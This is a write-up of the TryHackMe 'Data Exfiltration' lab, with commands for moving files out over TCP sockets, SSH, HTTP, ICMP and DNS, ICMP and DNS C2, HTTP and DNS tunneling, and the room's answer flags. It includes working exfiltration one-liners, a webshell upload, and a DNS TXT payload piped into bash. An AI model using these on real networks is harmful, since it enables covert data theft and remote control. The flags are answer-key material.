# TryHackMe: Data Exfiltration — Writeup

**Date:** 2026-12-02
**Room:** [Data Exfiltration](https://tryhackme.com/room/dataxexfilt)
**Type:** Guided / educational (red team path)
**Attack machine:** Kali (WSL) over the THM VPN

---

## Room Overview

An introduction to moving data out of a compromised network over protocols that blend in with normal traffic: raw TCP sockets, SSH, HTTP(S), ICMP and DNS. The room also covers C2 over ICMP and DNS, and tunneling over HTTP (Neo-reGeorg) and DNS (iodine).

### Lab network

| Host | IP | Network |
| --- | --- | --- |
| jump.thm.com (JumpBox) | 192.168.0.133 / 10.145.176.124 (public) | Net 1 + Net 2 |
| victim1.thm.com | 192.168.0.101 (SSH via JumpBox :2022) | Net 2 |
| web.thm.com | 192.168.0.100 | Net 2 |
| icmp.thm.com | 192.168.0.121 | Net 2 |
| uploader.thm.com | 172.20.0.100 (web via JumpBox `/uploader`) | Net 1 |
| victim2.thm.com | 172.20.0.101 (SSH via JumpBox :2122) | Net 1 |
| flag.thm.com | 172.20.0.120 | Net 1 |
| attacker.thm.com | 172.20.0.200 (SSH via JumpBox :2322) | Net 1 |

All lab credentials are `thm:tryhackme`.

**Practical note:** you need several shells at the same time (listener and sender). Without tmux, open separate Kali terminals: one SSH'd to the JumpBox and one to each victim through the forwarded ports. Before running anything, check the prompt, because most of the mistakes in this room came from running a command on the wrong host.

---

## Three Use Cases (Task 3)

| Scenario | Traffic direction |
| --- | --- |
| Traditional exfiltration | One way, inside → outside. The attacker doesn't care about replies |
| C2 communications | Both ways, with a limited number of request/response pairs |
| Tunneling | Both ways, continuously for the life of the connection |

- Continuous send/receive → **Tunneling**
- One direction → **Traditional Data Exfiltration**

---

## Task 4 — TCP Socket

The noisiest method, because it uses a non-standard protocol. It's only reasonable when you know nothing is inspecting traffic.

**Listener (JumpBox):**
```bash
nc -lvp 8080 > /tmp/task4-creds.data
```

**Sender (victim1):** archive, then base64, then EBCDIC, then a bash `/dev/tcp` socket:
```bash
tar zcf - task4/ | base64 | dd conv=ebcdic > /dev/tcp/192.168.0.133/8080
```

**Restore (JumpBox):**
```bash
cd /tmp && dd conv=ascii if=task4-creds.data | base64 -d > task4-creds.tar
tar xvf task4-creds.tar && cat task4/creds.txt
```

> Gotcha: `Connection refused` meant the listener was running in the local Kali shell, not on the JumpBox. The listener has to be on 192.168.0.133.

**Answer:** relies on **non-standard** protocols.

---

## Task 5 — SSH

The SSH client runs a single remote command, and stdin is piped across the encrypted channel, so scp isn't needed.

```bash
# victim1
tar cf - task5/ | ssh thm@jump.thm.com "cd /tmp/; tar xpf -"
# JumpBox
cat /tmp/task5/creds.txt
```

**Answer:** All packets are encrypted → **T**

---

## Task 6 — HTTP(S)

POST is preferred over GET because GET parameters end up in the web server's access log and POST bodies don't. That difference is also how Q1 is solved.

### Q1 — flag in the Apache log

```bash
ssh thm@web.thm.com
sudo cat /var/log/apache2/access.log
```
```
"GET /example.php?flag=VEhNe0g3N1AtRzM3LTE1LWYwdW42fQo= HTTP/1.1"
```
The parameter is `flag`, not `file` as the task text implies.
```bash
echo VEhNe0g3N1AtRzM3LTE1LWYwdW42fQo= | base64 -d
```
**Flag:** `THM{H77P-G37-15-f0un6}`

### POST exfiltration

```bash
# victim1 → contact.php writes $_POST['file'] to /tmp/http.bs64
curl --data "file=$(tar zcf - task6 | base64)" http://web.thm.com/contact.php

# web.thm.com — URL decoding turned '+' into ' ', so restore it
sudo sed -i 's/ /+/g' /tmp/http.bs64
cat /tmp/http.bs64 | base64 -d | tar xvfz -
cat task6/creds.txt          # extracts relative to cwd, not under tmp/
```

### Q2 — HTTP tunneling with Neo-reGeorg

Neo-reGeorg isn't preinstalled on Kali:
```bash
git clone https://github.com/L-codes/Neo-reGeorg.git ~/Neo-reGeorg && cd ~/Neo-reGeorg
python3 neoreg.py generate -k thm
```

Upload `tunnel.php` to the uploader with curl instead of a browser. The form fields are `fileToUpload`, `passForUpload` and `submit`, and the key is `admin`:
```bash
curl -s -F "fileToUpload=@neoreg_servers/tunnel.php" -F "passForUpload=admin" -F "submit=1" \
  http://10.145.176.124/uploader/index.php
```

Start the tunnel, which opens a local SOCKS5 proxy on 127.0.0.1:1080:
```bash
python3 neoreg.py -k thm -u http://10.145.176.124/uploader/files/tunnel.php
```

Request the flag host through the tunnel. flag.thm.com only returns the flag to requests that come from the uploader machine:
```bash
curl --socks5 127.0.0.1:1080 http://172.20.0.120:80/flag
```
**Flag:** `THM{H77p_7unn3l1n9_l1k3_l337}`

---

## Task 7 — ICMP

The optional **Data** section of an ICMP echo packet can carry arbitrary bytes. Linux `ping -p <hex>` puts up to 16 bytes there. Metasploit's `auxiliary/server/icmp_exfil` reassembles data between `BOF<filename>` and `EOF` trigger packets that `nping --data-string` sends.

**Q1:** **Data**

### C2 over ICMP (icmpdoor)

```bash
# icmp.thm.com (victim / agent)
sudo icmpdoor -i eth0 -d 192.168.0.133

# JumpBox (C2 server)
sudo icmp-cnc -i eth1 -d 192.168.0.121
shell: getFlag
shell: [+] Check the flag: /tmp/flag.txt
shell: cat /tmp/flag.txt
```
**Q2 flag:** `THM{g0t-1cmp-p4k3t!}`

---

## Task 8 — DNS Configuration

The lab provides a DNS management UI for `tunnel.com` at `http://10.145.176.124/`. A preconfigured nameserver already points to the attacker machine:

| Record | Type | Value |
| --- | --- | --- |
| attNS.tunnel.com | A | 172.20.0.200 |
| att.tunnel.com | NS | attNS.tunnel.com |

```bash
dig +short flag.thm.com
```
**Answer:** `172.20.0.120`

---

## Task 9 — DNS Exfiltration and C2

**Limits:** a label can be at most **63** characters and the full FQDN at most **255**.

### Exfiltration (victim2 → attacker)

```bash
# attacker
sudo tcpdump -i eth0 udp port 53 -v

# victim2 — base64, 18-char labels, one query
cat task9/credit.txt | base64 | tr -d "\n" | fold -w18 | sed 's/.*/&./' | tr -d "\n" \
  | sed s/$/att.tunnel.com/ | awk '{print "dig +short " $1}' | bash

# attacker — strip the domain and decode
echo "<captured-name>" | cut -d"." -f1-8 | tr -d "." | base64 -d
```

### C2 via TXT record

Read the record before piping it into bash:
```bash
dig +short -t TXT flag.tunnel.com
# "YmFzaCAtYyAvdXNyL2xvY2FsL3NiaW4vZmxhZy5zaAo="  →  bash -c /usr/local/sbin/flag.sh

dig +short -t TXT flag.tunnel.com | tr -d "\"" | base64 -d | bash
```
**Flag:** `THM{C-tw0-C0mmun1c4t10ns-0v3r-DN5}`

---

## Task 10 — DNS Tunneling (iodine)

The goal is to reach Net 2 from the attacker on Net 1, with IP traffic carried inside DNS queries.

```bash
# attacker (server) — creates dns0 at 10.1.1.1
sudo iodined -f -c -P thmpass 10.1.1.1/24 att.tunnel.com

# JumpBox (client) — dns0 at 10.1.1.2, then detaches
sudo iodine -P thmpass att.tunnel.com

# attacker (second shell) — SSH dynamic forward over the tunnel
ssh thm@10.1.1.2 -4 -f -N -D 1080
curl --socks5 127.0.0.1:1080 http://192.168.0.100/test.php
```

| Question | Answer |
| --- | --- |
| Interfaces after iodine connects | **4** |
| Interface created by iodined | **dns0** |
| Flag | `THM{DN5-Tunn311n9-1s-c00l}` |

> Gotcha: the attacker container shows only 3 interfaces (`lo`, `eth0`, `dns0`), even with `ifconfig -a`. The expected answer of 4 matches the **JumpBox**, which has `lo`, `eth0`, `eth1` and `dns0`.

---

## Answer Summary

| Task | Question | Answer |
| --- | --- | --- |
| 3 | Continuous traffic | Tunneling |
| 3 | One-direction traffic | Traditional Data Exfiltration |
| 4 | TCP sockets rely on ___ protocols | non-standard |
| 5 | SSH packets encrypted? | T |
| 6 | Apache log flag | `THM{H77P-G37-15-f0un6}` |
| 6 | HTTP tunnel flag | `THM{H77p_7unn3l1n9_l1k3_l337}` |
| 7 | ICMP section for data | Data |
| 7 | ICMP C2 flag | `THM{g0t-1cmp-p4k3t!}` |
| 8 | flag.thm.com IP | 172.20.0.120 |
| 9 | Max label length | 63 |
| 9 | Max FQDN length | 255 |
| 9 | DNS C2 flag | `THM{C-tw0-C0mmun1c4t10ns-0v3r-DN5}` |
| 10 | Interface count | 4 |
| 10 | iodined interface | dns0 |
| 10 | DNS tunnel flag | `THM{DN5-Tunn311n9-1s-c00l}` |

---

## Key Takeaways

1. **Encode, don't encrypt, for evasion.** base64, EBCDIC and tar hide the content and file type from casual inspection, but anyone who recognises the encoding can reverse them.
2. **GET leaks into logs, POST doesn't.** That's why the Q1 flag was sitting in access.log.
3. **URL encoding breaks base64.** A `+` becomes a space in form data. Either fix it on the server with `sed`, or send with `--data-urlencode`.
4. **ICMP and DNS are rarely filtered or monitored**, which is why they work for C2 and tunneling. They are also noisy at volume: 10 MB over DNS takes more than 50k queries.
5. **Read a TXT payload before you `| bash` it.** The same habit applies to real C2 droppers.
6. **Defender view:** look for long or high-entropy subdomains, unusual volumes of TXT/NULL queries, ICMP packets with non-default payloads, and webshells such as `tunnel.php` in upload directories.
